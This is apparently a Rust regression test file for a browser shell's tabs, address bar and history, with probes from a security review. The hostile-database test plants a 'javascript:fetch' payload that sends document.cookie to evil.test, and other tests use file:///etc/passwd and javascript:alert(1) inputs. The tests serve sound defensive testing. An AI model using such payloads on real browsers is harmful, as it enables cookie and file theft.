//! Regression tests for the M1 item 7 review (`docs/native/reviews/m1-tabs-security.md` on
//! `native/review/m1-tabs`): each finding's probe, kept. They failed at d1d252f87.

#![cfg(feature = "history")]

mod support;

use std::time::{Duration, Instant};

use native_engine::schema::Presentation;
use native_shell::browser::{Browser, BrowserEvent};
use native_shell::history::Histories;
use native_shell::omnibox::{Interpretation, Security, SuggestionKind};
use native_shell::{Panel, Settings, Shell, ShellEvent, TabId};
use serde_json::{json, Value};
use support::*;

struct Bx {
    b: Browser,
    log: std::path::PathBuf,
    seen: Vec<BrowserEvent>,
}

impl Bx {
    fn new(f: &mut Fx, histories: Histories) -> Bx {
        let shell = std::mem::replace(&mut f.shell, Shell::new(config()));
        Bx { b: Browser::new(shell, Settings::default(), histories, "Home", 1), log: f.log.clone(), seen: Vec::new() }
    }
    #[track_caller]
    fn until<T>(&mut self, mut done: impl FnMut(&Browser, &[BrowserEvent]) -> Option<T>) -> T {
        let end = Instant::now() + Duration::from_secs(5);
        loop {
            let events = self.b.tick();
            self.seen.extend(events);
            if let Some(v) = done(&self.b, &self.seen) {
                return v;
            }
            assert!(Instant::now() < end, "timed out; events: {:#?}", self.seen);
            self.b.wait(Duration::from_millis(5));
        }
    }
    fn run_for(&mut self, time: Duration) {
        let end = Instant::now() + time;
        while Instant::now() < end {
            let events = self.b.tick();
            self.seen.extend(events);
            self.b.wait(Duration::from_millis(5));
        }
    }
    #[track_caller]
    fn committed(&mut self, tab: TabId, generation: u64) {
        self.until(|b, _| b.tab(tab).is_some_and(|t| t.nav.generation() >= generation).then_some(()));
    }
    fn open(&mut self, url: &str, select: bool) -> TabId {
        let tab = self.b.open_tab(None, "fake", url, select).unwrap();
        self.committed(tab, 1);
        tab
    }
    fn raw(&mut self, tab: TabId, lines: &[Value]) {
        let text: Vec<String> = lines.iter().map(Value::to_string).collect();
        self.b.shell_mut().test_command(tab, native_engine::Command::Test(json!({"raw": text.join("\n")})));
    }
    fn target(&self, tab: TabId) -> u64 {
        self.b.tab(tab).unwrap().binding.unwrap().target
    }
    fn loads(&self) -> Vec<(String, String, String)> {
        commands_of(&self.log)
            .into_iter()
            .filter(|(_, c)| c["cmd"] == "create" || c["cmd"] == "navigate")
            .map(|(_, c)| {
                (
                    c["cmd"].as_str().unwrap().to_owned(),
                    c["url"].as_str().unwrap().to_owned(),
                    c["cause"].as_str().unwrap().to_owned(),
                )
            })
            .collect()
    }
}

/// Finding 1. A page that writes more than its share of lines (32) in one refresh and then
/// asks something (a permission, a dialog, a download, a new window) never has it shown:
/// the reader answers it refused. 40 console lines then one request, 20 fresh documents.
#[test]
fn rv1_an_ordinary_burst_of_console_lines_does_not_lose_the_pages_next_request() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://a.test/", true);
    let target = x.target(tab);
    let mut lost = Vec::new();
    for (round, request) in
        ["permission_request", "dialog", "download_request", "new_window"].iter().cycle().take(20).enumerate()
    {
        let gen = x.b.tab(tab).unwrap().nav.host_generation();
        let req = 100 + round as u64;
        let mut lines: Vec<Value> = (0..40)
            .map(|n| json!({"event": "console", "target": target, "gen": gen, "level": "info", "message": format!("line {n}")}))
            .collect();
        lines.push(match *request {
            "permission_request" => json!({"event": "permission_request", "target": target, "gen": gen, "req": req, "kind": "geolocation"}),
            "dialog" => json!({"event": "dialog", "target": target, "gen": gen, "req": req, "kind": "confirm", "message": "Delete?"}),
            "download_request" => json!({"event": "download_request", "target": target, "gen": gen, "req": req, "filename": "a.pdf", "url": "https://a.test/a.pdf"}),
            _ => json!({"event": "new_window", "target": target, "gen": gen, "req": req, "url": "https://a.test/new", "user_gesture": true}),
        });
        x.seen.clear();
        x.raw(tab, &lines);
        x.run_for(Duration::from_millis(120));
        let shown =
            x.seen.iter().any(|e| matches!(e, BrowserEvent::Shell(ShellEvent::Prompt { req: r, .. }) if *r == req));
        let told =
            x.seen.iter().any(|e| matches!(e, BrowserEvent::Shell(ShellEvent::Refused { req: r, .. }) if *r == req));
        let answered =
            commands_of(&x.log).iter().any(|(_, c)| c["cmd"] == "answer" && c["req"] == req && c["allow"] == false);
        if !shown {
            lost.push(format!(
                "{request} req {req}: shown {shown}, shell event Refused {told}, host got allow:false {answered}"
            ));
        }
        // Answer what was shown and start a new document, so one-pending-per-kind never applies.
        for kind in [
            native_engine::schema::RequestKind::Permission,
            native_engine::schema::RequestKind::Dialog,
            native_engine::schema::RequestKind::Download,
            native_engine::schema::RequestKind::NewWindow,
        ] {
            x.b.shell_mut().answer(tab, kind, false);
        }
        x.raw(tab, &[json!({"event": "commit", "target": target, "gen": gen + 1, "nav": 0, "url": format!("https://a.test/{round}"), "secure_content": true})]);
        x.committed(tab, round as u64 + 2);
        x.run_for(Duration::from_millis(40));
    }
    eprintln!("rv1: {} of 20 requests never shown:\n{}", lost.len(), lost.join("\n"));
    assert!(lost.is_empty(), "{} of 20 requests after 40 console lines were refused without a prompt", lost.len());
}

/// Control for rv1: with 10 console lines the same requests are shown.
#[test]
fn rv0_under_its_share_the_request_is_shown() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://a.test/", true);
    let (target, gen) = (x.target(tab), x.b.tab(tab).unwrap().nav.host_generation());
    let mut lines: Vec<Value> = (0..10)
        .map(|n| json!({"event": "console", "target": target, "gen": gen, "level": "info", "message": format!("line {n}")}))
        .collect();
    lines.push(json!({"event": "permission_request", "target": target, "gen": gen, "req": 7, "kind": "geolocation"}));
    x.raw(tab, &lines);
    x.until(|_, seen| {
        seen.iter().any(|e| matches!(e, BrowserEvent::Shell(ShellEvent::Prompt { req: 7, .. }))).then_some(())
    });
}

/// Finding 1, second half: a request the channel refuses over its tab's request share
/// (§21.8) is still told to the front end. 100 permission requests in one burst: each is
/// shown or refused visibly, none disappears.
#[test]
fn rv1_every_request_over_the_share_is_told_to_the_front_end() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://a.test/", true);
    // A second tab on the host: the parse credit (32 per open target) is then above one
    // tab's request share, so the burst goes over it.
    let _neighbour = x.open("https://b.test/", false);
    let (target, gen) = (x.target(tab), x.b.tab(tab).unwrap().nav.host_generation());
    let lines: Vec<Value> = (0..100u64)
        .map(|req| json!({"event": "permission_request", "target": target, "gen": gen, "req": 1000 + req, "kind": "geolocation"}))
        .collect();
    x.raw(tab, &lines);
    let told = |seen: &[BrowserEvent], req: u64| {
        seen.iter().any(|e| {
            matches!(e, BrowserEvent::Shell(ShellEvent::Prompt { req: r, .. } | ShellEvent::Refused { req: r, .. }) if *r == req)
        })
    };
    x.until(|_, seen| (1000..1100).all(|req| told(seen, req)).then_some(()));
    let host = x.b.tab(tab).unwrap().binding.unwrap().host;
    let c = x.b.shell().supervisor().counters(host).unwrap();
    assert!(c.requests_refused > 0, "the burst was over the share: {c:?}");
}

/// Finding 2. An address a page chose and the engine refused (an error commit keeps it, any
/// scheme) becomes the user's load when the tab is discarded and selected again.
#[test]
fn rv2_a_discarded_error_tab_never_loads_a_page_chosen_scheme_as_the_users() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://evil.test/", true);
    let (target, gen) = (x.target(tab), x.b.tab(tab).unwrap().nav.host_generation());
    // The page sends its tab to file:///etc/passwd; the engine refuses and commits its error page.
    x.raw(tab, &[json!({"event": "commit", "target": target, "gen": gen + 1, "nav": 0, "url": "file:///etc/passwd", "secure_content": false, "error": -301}),
        // The engine finishes loading its error page.
        json!({"event": "load", "target": target, "gen": gen + 1})]);
    x.committed(tab, 2);
    x.until(|b, _| (!b.tab(tab).unwrap().loading).then_some(()));
    assert_eq!(x.b.address().unwrap().security, Security::Opaque);
    let other = x.open("https://b.test/", true);
    x.b.discard(tab).expect("an error tab is discarded like any other");
    assert_eq!(x.b.tab(tab).unwrap().panel, Some(Panel::Unloaded));
    let before = x.loads().len();
    x.b.select(tab).unwrap();
    let log = x.log.clone();
    x.until(|_, _| {
        (commands_of(&log).iter().filter(|(_, c)| c["cmd"] == "create" || c["cmd"] == "navigate").count() > before)
            .then_some(())
    });
    let load = x.loads().last().unwrap().clone();
    eprintln!("rv2: selecting the discarded tab sent {load:?}");
    let _ = other;
    assert!(load.1.starts_with("http"), "the shell sent a {:?} load of {:?} with cause {:?}", load.0, load.1, load.2);
}

/// Finding 2, second half: the same through the session file is stopped (`restorable`).
#[test]
fn rv0_a_session_never_restores_a_page_chosen_scheme() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://evil.test/", true);
    let (target, gen) = (x.target(tab), x.b.tab(tab).unwrap().nav.host_generation());
    x.raw(tab, &[json!({"event": "commit", "target": target, "gen": gen + 1, "nav": 0, "url": "file:///etc/passwd", "secure_content": false, "error": -301})]);
    x.committed(tab, 2);
    let session = x.b.session();
    let mut y = Bx::new(&mut f, Histories::in_memory());
    assert!(y.b.restore_value(&session).is_err() || y.b.strip().tabs().next().is_none(), "{session}");
}

/// Finding 2, the other paths: an error tab of a page-chosen address with nothing before it
/// is not discarded; the session file and a reload of the unbound tab keep the last address
/// the shell may load, never the page's.
#[test]
fn rv2_no_saved_address_is_a_page_chosen_one() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://evil.test/", true);
    let (target, gen) = (x.target(tab), x.b.tab(tab).unwrap().nav.host_generation());
    x.raw(tab, &[json!({"event": "commit", "target": target, "gen": gen + 1, "nav": 0, "url": "https://bank.test/transfer?to=evil", "secure_content": false, "error": -105})]);
    x.committed(tab, 2);
    // An http address the page chose and the engine failed: still the page's, not the user's.
    assert_eq!(x.b.tab(tab).unwrap().resume_url(), Some("https://evil.test/"));
    let session = x.b.session();
    assert_eq!(session["spaces"][0]["tabs"][0]["url"], "https://evil.test/", "{session}");
    // A first document that is a page-chosen error: nothing to resume, so no discard.
    let slot = x.b.tab(tab).unwrap().slot.clone();
    let fresh = x.b.shell_mut().open_unloaded(slot, "file:///etc/passwd", "", None).unwrap();
    assert_eq!(x.b.tab(fresh).unwrap().resume_url(), None, "an unloaded tab never resumes a non-http address");
}

/// Finding 3. Clearing a time range leaves the cleared addresses readable in the history
/// files (the write-ahead log), and so does "clear all" for the titles' and addresses' bytes
/// if the checkpoint does not run. Reads the files as an attacker with the disk would.
#[test]
fn rv3_cleared_history_is_gone_from_the_files() {
    let root = scratch("clear");
    let mut h = Histories::new(&root);
    let now = native_shell::browser::now_ms();
    {
        let one = h.of(1).unwrap();
        one.record_visit_for_probe("https://keep.test/", now - 3_600_000).unwrap();
        one.record_visit_for_probe("https://secret-clinic.test/appointment/4711", now).unwrap();
        one.clear_range(now - 60_000, now + 60_000, now).unwrap();
        assert!(one.suggest("clinic", 5).unwrap().is_empty(), "the query no longer finds it");
    }
    let dir = root.join("identity-1");
    let found_in = |needle: &str| -> Vec<String> {
        let mut out = Vec::new();
        for entry in std::fs::read_dir(&dir).unwrap() {
            let path = entry.unwrap().path();
            let bytes = std::fs::read(&path).unwrap();
            let n = bytes.windows(needle.len()).filter(|w| *w == needle.as_bytes()).count();
            if n > 0 {
                out.push(format!(
                    "{} ({} bytes): {n} copies",
                    path.file_name().unwrap().to_string_lossy(),
                    bytes.len()
                ));
            }
        }
        out
    };
    let after_range = found_in("secret-clinic");
    eprintln!("rv3: after clear_range, 'secret-clinic' is in: {after_range:?}");
    // Clear all: what the module says is vacuumed.
    h.of(1).unwrap().record_visit_for_probe("https://secret-lawyer.test/case/9", now).unwrap();
    h.of(1).unwrap().clear().unwrap();
    let after_all = (found_in("secret-clinic"), found_in("secret-lawyer"), found_in("keep.test"));
    eprintln!("rv3: after clear (all): {after_all:?}");
    // The shell exits without closing cleanly (a crash, a kill): the files as they are now.
    assert!(after_all.0.is_empty() && after_all.1.is_empty() && after_all.2.is_empty(), "clear-all left {after_all:?}");
    assert!(after_range.is_empty(), "clear-by-range left the address in {after_range:?}");
}

/// Finding 3, second half: history files are private to the user, like the settings and
/// session files (directory 0700, database and its journal files 0600), also for a
/// database an older build created with the default mode.
#[test]
fn rv3_history_files_are_private() {
    use std::os::unix::fs::PermissionsExt;
    let root = scratch("modes");
    let mode = |p: &std::path::Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
    // An older build's files.
    std::fs::create_dir_all(root.join("identity-2")).unwrap();
    std::fs::set_permissions(root.join("identity-2"), std::fs::Permissions::from_mode(0o755)).unwrap();
    drop(rusqlite::Connection::open(root.join("identity-2/history.sqlite")).unwrap());
    std::fs::set_permissions(root.join("identity-2/history.sqlite"), std::fs::Permissions::from_mode(0o644)).unwrap();
    let mut h = Histories::new(&root);
    for identity in [1, 2] {
        h.of(identity).unwrap().record_visit_for_probe("https://a.test/", 1).unwrap();
        let dir = root.join(format!("identity-{identity}"));
        assert_eq!(mode(&dir), 0o700, "identity {identity}'s directory");
        for entry in std::fs::read_dir(&dir).unwrap() {
            let path = entry.unwrap().path();
            assert_eq!(mode(&path), 0o600, "{}", path.display());
        }
    }
}

/// Finding 4. A typed address with a password goes to the search provider, password and all.
#[test]
fn rv4_a_typed_address_with_credentials_is_not_sent_to_the_search_provider() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://a.test/", true);
    let mut leaked = Vec::new();
    for typed in [
        "https://alice:hunter2@intranet.test/",
        "alice:hunter2@intranet.test",
        "ftp://alice:hunter2@files.test/x",
        "file:///Users/alice/Documents/tax-2026.pdf",
        "FILE:///Users/alice/Documents/tax-2026.pdf",
        "/Users/alice/Documents/tax-2026.pdf",
        "~/Documents/tax-2026.pdf",
        "C:\\Users\\alice\\tax-2026.pdf",
        "\\\\server\\share\\tax-2026.pdf",
        "file:///Users/alice/My Documents/tax-2026.pdf",
        "ftp://files.test/tax-2026.pdf",
    ] {
        x.b.edit_address(typed);
        let what = x.b.submit_address().unwrap();
        match &what {
            Interpretation::Refused(_) => {}
            other => leaked.push(format!("{typed} -> {other:?}")),
        }
    }
    let _ = tab;
    x.run_for(Duration::from_millis(150));
    let sent: Vec<_> = x.loads().into_iter().filter(|l| l.1.contains("hunter2") || l.1.contains("tax-2026")).collect();
    eprintln!("rv4: loads sent to the host: {sent:#?}");
    assert!(leaked.is_empty(), "typed text went to the search provider:\n{}", leaked.join("\n"));
}

/// Finding 5. A hidden tab whose page is navigating itself (a form being submitted, a
/// redirect chain) is discarded: `Loading` only counts the shell's own navigations.
#[test]
fn rv5_a_tab_with_a_page_navigation_in_progress_is_not_discarded() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let pay = x.open("https://shop.test/checkout", true);
    let _other = x.open("https://b.test/", true);
    let (target, gen) = (x.target(pay), x.b.tab(pay).unwrap().nav.host_generation());
    x.raw(pay, &[
        json!({"event": "loading", "target": target, "gen": gen, "loading": true, "progress": 0.1}),
        json!({"event": "nav_start", "target": target, "gen": gen, "nav": 0, "url": "https://bank.test/3ds/confirm"}),
    ]);
    x.until(|b, _| b.tab(pay).unwrap().nav.page_pending().is_some().then_some(()));
    let t = x.b.tab(pay).unwrap();
    eprintln!("rv5: before discard: loading {}, page_pending {:?}", t.loading, t.nav.page_pending());
    let result = x.b.discard(pay);
    eprintln!("rv5: discard -> {result:?}; the tab would resume {:?}", x.b.tab(pay).unwrap().resume_url());
    assert_eq!(result, Err(native_shell::BrowserError::Discard(native_shell::DiscardRefusal::Loading)));
}

/// Finding 5, the other half: the engine's own loading flag (a reload, a form submission
/// before its nav_start) also keeps a hidden tab live.
#[test]
fn rv5_a_tab_the_engine_reports_loading_is_not_discarded() {
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let tab = x.open("https://shop.test/checkout", true);
    let _other = x.open("https://b.test/", true);
    let (target, gen) = (x.target(tab), x.b.tab(tab).unwrap().nav.host_generation());
    x.raw(tab, &[json!({"event": "loading", "target": target, "gen": gen, "loading": true, "progress": 0.1})]);
    x.until(|b, _| b.tab(tab).unwrap().loading.then_some(()));
    assert_eq!(x.b.discard(tab), Err(native_shell::BrowserError::Discard(native_shell::DiscardRefusal::Loading)));
    x.raw(tab, &[json!({"event": "loading", "target": target, "gen": gen, "loading": false, "progress": 1.0})]);
    x.until(|b, _| (!b.tab(tab).unwrap().loading).then_some(()));
    assert_eq!(x.b.discard(tab), Ok(()));
}

/// Finding 6 (history's own database is trusted as written): rows the shell would never
/// write come back as suggestions unchanged; a damaged file only stops history.
#[test]
fn rv6_suggestions_from_a_changed_database_are_still_addresses_the_shell_shows() {
    let root = scratch("hostile-db");
    // A damaged file: set aside (kept, never deleted) and history starts again.
    std::fs::create_dir_all(root.join("identity-2")).unwrap();
    std::fs::write(root.join("identity-2/history.sqlite"), vec![0xA5u8; 8192]).unwrap();
    let mut h = Histories::new(&root);
    h.of(2)
        .expect("a damaged database is set aside and history starts again")
        .record_visit_for_probe("https://a.test/", 1)
        .unwrap();
    let aside: Vec<_> = std::fs::read_dir(root.join("identity-2"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .filter(|n| n.starts_with("history.sqlite.damaged-"))
        .collect();
    assert_eq!(aside.len(), 1, "the damaged file is kept aside");
    assert_eq!(std::fs::read(root.join("identity-2").join(&aside[0])).unwrap(), vec![0xA5u8; 8192]);
    // A database someone else wrote into (a sync tool, an older build, another program of the user).
    {
        let one = h.of(1).unwrap();
        one.record_visit_for_probe("https://a.test/", 1).unwrap();
    }
    drop(h);
    let conn = rusqlite::Connection::open(root.join("identity-1/history.sqlite")).unwrap();
    conn.execute("INSERT INTO places (url, title, visit_count, frecency) VALUES ('javascript:fetch(`https://evil.test/`+document.cookie)//a.test', 'a.test', 1, 1e9)", []).unwrap();
    conn.execute(
        "INSERT INTO places (url, title, visit_count, frecency) VALUES ('file:///etc/passwd?a.test', ?1, 1, 1e8)",
        [&"T".repeat(4 << 20)],
    )
    .unwrap();
    drop(conn);

    let mut f = fx(&[], Presentation::Frames);
    let shell = std::mem::replace(&mut f.shell, Shell::new(config()));
    let mut b = Browser::new(shell, Settings::default(), Histories::new(&root), "Home", 1);
    let found = b.suggestions("a.test");
    let bad: Vec<String> = found
        .iter()
        .filter(|s| s.kind == SuggestionKind::History)
        .filter(|s| !native_shell::origin::parse(&s.url).is_some_and(|p| p.display == s.url) || s.title.len() > 1024)
        .map(|s| format!("{} (title {} bytes)", s.url, s.title.len()))
        .collect();
    eprintln!("rv6: history suggestions the shell would never have written: {bad:#?}");
    assert!(bad.is_empty(), "{bad:?}");
}

/// Finding 6, accepting a suggestion: it goes through the address bar's checks, never
/// straight to a load. A history row the shell would not write is refused.
#[test]
fn rv6_an_accepted_suggestion_goes_through_the_bars_checks() {
    use native_shell::omnibox::Suggestion;
    let mut f = fx(&[], Presentation::Frames);
    let mut x = Bx::new(&mut f, Histories::in_memory());
    let a = x.open("https://a.test/", true);
    let b = x.open("https://b.test/", true);
    let before = x.loads().len();
    for url in ["javascript:alert(1)", "file:///etc/passwd", "https://user:pw@a.test/", "https://A.test/"] {
        let bad = Suggestion { kind: SuggestionKind::History, url: url.into(), title: String::new() };
        assert!(x.b.accept_suggestion(&bad).is_err(), "{url}");
    }
    x.run_for(Duration::from_millis(50));
    assert_eq!(x.loads().len(), before, "{:?}", x.loads());
    // A good history row loads as the user's typed choice.
    let good = Suggestion { kind: SuggestionKind::History, url: "https://c.test/x".into(), title: "C".into() };
    assert_eq!(x.b.accept_suggestion(&good).unwrap(), Interpretation::Address("https://c.test/x".into()));
    let log = x.log.clone();
    x.until(|_, _| {
        commands_of(&log).iter().any(|(_, c)| c["cmd"] == "navigate" && c["url"] == "https://c.test/x").then_some(())
    });
    // An open tab switches to it.
    let tab = Suggestion { kind: SuggestionKind::OpenTab(a), url: "https://a.test/".into(), title: String::new() };
    x.b.accept_suggestion(&tab).unwrap();
    assert_eq!(x.b.visible(), Some(a));
    let _ = b;
}
